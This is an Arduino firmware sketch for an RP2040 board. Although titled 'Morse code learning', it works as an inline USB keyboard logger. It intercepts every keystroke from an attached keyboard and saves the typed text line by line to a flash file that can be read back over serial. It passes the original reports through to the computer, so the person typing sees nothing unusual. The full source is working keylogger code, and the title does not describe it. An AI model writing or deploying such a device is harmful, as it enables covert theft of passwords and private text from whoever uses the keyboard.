
/*
 * MORSE CODE LEARNING
 * USB Keyboard Logger
 *
 * Based on Adafruit TinyUSB Host HID Remap Example
 * Original Adafruit MIT license and copyright notice
 * should be retained when redistributing the original example.
 */

#include <Arduino.h>
#include <LittleFS.h>
#include <string.h>
#include <ctype.h>
#include "usbh_helper.h"

// ==========================================
// USB HID DEVICE
// ==========================================

uint8_t const desc_hid_report[] = {
  TUD_HID_REPORT_DESC_KEYBOARD()
};

Adafruit_USBD_HID usb_hid(
  desc_hid_report,
  sizeof(desc_hid_report),
  HID_ITF_PROTOCOL_KEYBOARD,
  2,
  false
);

// ==========================================
// LITTLEFS STATUS
// ==========================================

bool filesystemReady = false;

// ==========================================
// KEYBOARD QUEUE
// ==========================================

const uint16_t QUEUE_SIZE = 512;

char keyQueue[QUEUE_SIZE];

volatile uint16_t queueHead = 0;
volatile uint16_t queueTail = 0;
volatile bool queueOverflow = false;

bool queuePush(char c) {

  uint16_t head =
    __atomic_load_n(&queueHead, __ATOMIC_RELAXED);

  uint16_t next = (head + 1) % QUEUE_SIZE;

  uint16_t tail =
    __atomic_load_n(&queueTail, __ATOMIC_ACQUIRE);

  if (next == tail) {
    __atomic_store_n(&queueOverflow, true, __ATOMIC_RELEASE);
    return false;
  }

  keyQueue[head] = c;

  __atomic_store_n(&queueHead, next, __ATOMIC_RELEASE);

  return true;
}

bool queuePop(char &c) {

  uint16_t tail =
    __atomic_load_n(&queueTail, __ATOMIC_RELAXED);

  uint16_t head =
    __atomic_load_n(&queueHead, __ATOMIC_ACQUIRE);

  if (tail == head) return false;

  c = keyQueue[tail];

  uint16_t next = (tail + 1) % QUEUE_SIZE;

  __atomic_store_n(&queueTail, next, __ATOMIC_RELEASE);

  return true;
}

// ==========================================
// KEYBOARD CONVERSION
// US KEYBOARD LAYOUT
// ==========================================

bool capsLock = false;
bool capsLockDown = false;

char convertKey(uint8_t key, uint8_t modifier) {

  bool shift = modifier & 0x22;

  if (key >= 0x04 && key <= 0x1D) {

    bool upper = shift ^ capsLock;

    char c = 'a' + (key - 0x04);

    return upper ? c - 32 : c;
  }

  if (key >= 0x1E && key <= 0x27) {

    const char normal[] = "1234567890";
    const char shifted[] = "!@#$%^&*()";

    uint8_t index = key - 0x1E;

    return shift ? shifted[index] : normal[index];
  }

  switch (key) {

    case 0x28: return '\n';
    case 0x2A: return '\b';
    case 0x2B: return '\t';
    case 0x2C: return ' ';

    case 0x2D: return shift ? '_' : '-';
    case 0x2E: return shift ? '+' : '=';
    case 0x2F: return shift ? '{' : '[';
    case 0x30: return shift ? '}' : ']';
    case 0x31: return shift ? '|' : '\\';

    case 0x33: return shift ? ':' : ';';
    case 0x34: return shift ? '"' : '\'';
    case 0x35: return shift ? '~' : '`';
    case 0x36: return shift ? '<' : ',';
    case 0x37: return shift ? '>' : '.';
    case 0x38: return shift ? '?' : '/';
  }

  return 0;
}

// ==========================================
// LINE BUFFER
// ==========================================

char lineBuffer[256];
size_t lineLength = 0;

// ==========================================
// SAVE LINE
// ==========================================

void saveLine() {

  if (!filesystemReady) {
    Serial.println("LittleFS is not mounted!");
    lineLength = 0;
    lineBuffer[0] = '\0';
    return;
  }

  File file = LittleFS.open("/typing.log", "a");

  if (!file) {
    Serial.println("File write error!");
  }
  else {

    file.write(
      (const uint8_t*)lineBuffer,
      lineLength
    );

    file.println();
    file.close();

    Serial.print("Saved: ");
    Serial.println(lineBuffer);
  }

  lineLength = 0;
  lineBuffer[0] = '\0';
}

// ==========================================
// PROCESS KEYBOARD QUEUE
// ==========================================

void processLogger() {

  char c;

  while (queuePop(c)) {

    if (c == '\n') {
      saveLine();
      continue;
    }

    if (c == '\b') {

      if (lineLength > 0) {
        lineLength--;
        lineBuffer[lineLength] = '\0';
      }

      continue;
    }

    if (lineLength < sizeof(lineBuffer) - 1) {

      lineBuffer[lineLength++] = c;
      lineBuffer[lineLength] = '\0';
    }
  }

  if (__atomic_exchange_n(
        &queueOverflow, false, __ATOMIC_ACQ_REL
      )) {

    Serial.println("WARNING: keyboard queue overflow!");
  }
}

// ==========================================
// READ FILE
// ==========================================

void readFile() {

  if (!filesystemReady) {
    Serial.println("LittleFS is not mounted!");
    return;
  }

  File file = LittleFS.open("/typing.log", "r");

  if (!file) {
    Serial.println("typing.log does not exist yet.");
    return;
  }

  Serial.println();
  Serial.println("===== TYPING.LOG =====");

  while (file.available()) {
    Serial.write(file.read());
  }

  file.close();

  Serial.println();
  Serial.println("===== END OF FILE =====");
}

// ==========================================
// DELETE / CLEAR FILE
// ==========================================

void deleteFile() {

  if (!filesystemReady) {
    Serial.println("LittleFS is not mounted!");
    return;
  }

  // Open in write mode to truncate the file
  File file = LittleFS.open("/typing.log", "w");

  if (!file) {
    Serial.println("Error clearing typing.log!");
    return;
  }

  file.close();

  // Clear unfinished line in RAM
  lineLength = 0;
  lineBuffer[0] = '\0';

  // Discard pending keyboard characters
  __atomic_store_n(
    &queueTail,
    __atomic_load_n(&queueHead, __ATOMIC_ACQUIRE),
    __ATOMIC_RELEASE
  );

  Serial.println("typing.log cleared successfully!");
}

// ==========================================
// FILESYSTEM INFO
// ==========================================

void filesystemInfo() {

  Serial.println();
  Serial.println("===== LITTLEFS INFO =====");

  if (!filesystemReady) {
    Serial.println("LittleFS is not mounted.");
    Serial.println("=========================");
    return;
  }

  File file = LittleFS.open("/typing.log", "r");

  if (file) {

    Serial.print("typing.log size: ");
    Serial.print(file.size());
    Serial.println(" bytes");

    file.close();
  }
  else {
    Serial.println("typing.log does not exist yet.");
  }

  Serial.println("=========================");
}

// ==========================================
// SERIAL COMMANDS
// ==========================================

char commandBuffer[32];
size_t commandLength = 0;

void executeCommand() {

  commandBuffer[commandLength] = '\0';

  for (size_t i = 0; i < commandLength; i++) {
    commandBuffer[i] =
      toupper((unsigned char)commandBuffer[i]);
  }

  char *command = commandBuffer;

  while (*command == ' ') {
    command++;
  }

  if (strcmp(command, "READ") == 0) {
    readFile();
  }
  else if (strcmp(command, "INFO") == 0) {
    filesystemInfo();
  }
  else if (strcmp(command, "DELETE") == 0) {
    deleteFile();
  }
  else if (strlen(command) > 0) {
    Serial.println("Unknown command.");
    Serial.println("Commands: READ, INFO, DELETE");
  }

  commandLength = 0;
}

// ==========================================
// PROCESS SERIAL INPUT
// ACCEPT CR, LF AND CRLF
// ==========================================

void processSerial() {

  while (Serial.available()) {

    char c = Serial.read();

    if (c == '\r' || c == '\n') {

      if (commandLength > 0) {
        executeCommand();
      }

      continue;
    }

    if (commandLength < sizeof(commandBuffer) - 1) {
      commandBuffer[commandLength++] = c;
    }
  }
}

// ==========================================
// SETUP - CORE 0
// ==========================================

void setup() {

  Serial.begin(115200);

  // Preserve working USB HID initialization
  usb_hid.begin();

  Serial.println();
  Serial.println("Initializing LittleFS...");

  filesystemReady = LittleFS.begin();

  if (filesystemReady) {
    Serial.println("LittleFS initialized OK!");
  }
  else {
    Serial.println("LittleFS initialization ERROR!");
    Serial.println("Check Arduino IDE Flash Size settings.");
  }

  Serial.println();
  Serial.println("MORSE CODE LEARNING");
  Serial.println("USB Keyboard Logger");
  Serial.println();

  Serial.println("Commands:");
  Serial.println("READ   - Display typing.log");
  Serial.println("INFO   - Filesystem information");
  Serial.println("DELETE - Clear typing.log");

  Serial.println();
  Serial.println("System ready.");
}

// ==========================================
// LOOP - CORE 0
// ==========================================

void loop() {

  processLogger();
  processSerial();
}

// ==========================================
// CORE 1 - USB HOST
// ==========================================

void setup1() {

  rp2040_configure_pio_usb();

  USBHost.begin(1);
}

void loop1() {

  USBHost.task();
}

// ==========================================
// USB HOST CALLBACKS
// ==========================================

extern "C" {

void tuh_hid_mount_cb(
  uint8_t dev_addr,
  uint8_t instance,
  uint8_t const *desc_report,
  uint16_t desc_len
) {

  (void) desc_report;
  (void) desc_len;

  uint16_t vid, pid;

  tuh_vid_pid_get(dev_addr, &vid, &pid);

  Serial.printf(
    "HID mounted: VID=%04x PID=%04x\n",
    vid, pid
  );

  uint8_t protocol =
    tuh_hid_interface_protocol(dev_addr, instance);

  if (protocol == HID_ITF_PROTOCOL_KEYBOARD) {

    Serial.println("USB Keyboard detected!");

    tuh_hid_receive_report(dev_addr, instance);
  }
}

void tuh_hid_umount_cb(
  uint8_t dev_addr,
  uint8_t instance
) {

  (void) dev_addr;
  (void) instance;

  Serial.println("Keyboard disconnected");
}

void tuh_hid_report_received_cb(
  uint8_t dev_addr,
  uint8_t instance,
  uint8_t const *report,
  uint16_t len
) {

  if (len == 8) {

    hid_keyboard_report_t original_report;

    memcpy(
      &original_report,
      report,
      sizeof(original_report)
    );

    // CAPS LOCK
    bool capsPressed = false;

    for (int i = 0; i < 6; i++) {

      if (original_report.keycode[i] == 0x39) {
        capsPressed = true;
      }
    }

    if (capsPressed && !capsLockDown) {
      capsLock = !capsLock;
    }

    capsLockDown = capsPressed;

    // Detect newly pressed keys
    static uint8_t previousKeys[6] = {0};

    for (int i = 0; i < 6; i++) {

      uint8_t key = original_report.keycode[i];

      if (key == 0 || key == 0x39) {
        continue;
      }

      bool alreadyPressed = false;

      for (int j = 0; j < 6; j++) {

        if (previousKeys[j] == key) {
          alreadyPressed = true;
          break;
        }
      }

      if (!alreadyPressed) {

        char c = convertKey(
          key,
          original_report.modifier
        );

        if (c != 0) {
          queuePush(c);
        }
      }
    }

    for (int i = 0; i < 6; i++) {
      previousKeys[i] = original_report.keycode[i];
    }

    // Forward original keyboard report
    while (!usb_hid.ready()) {
      yield();
    }

    usb_hid.sendReport(
      0,
      &original_report,
      sizeof(original_report)
    );
  }

  if (!tuh_hid_receive_report(dev_addr, instance)) {
    Serial.println("Error receiving keyboard report");
  }
}

}
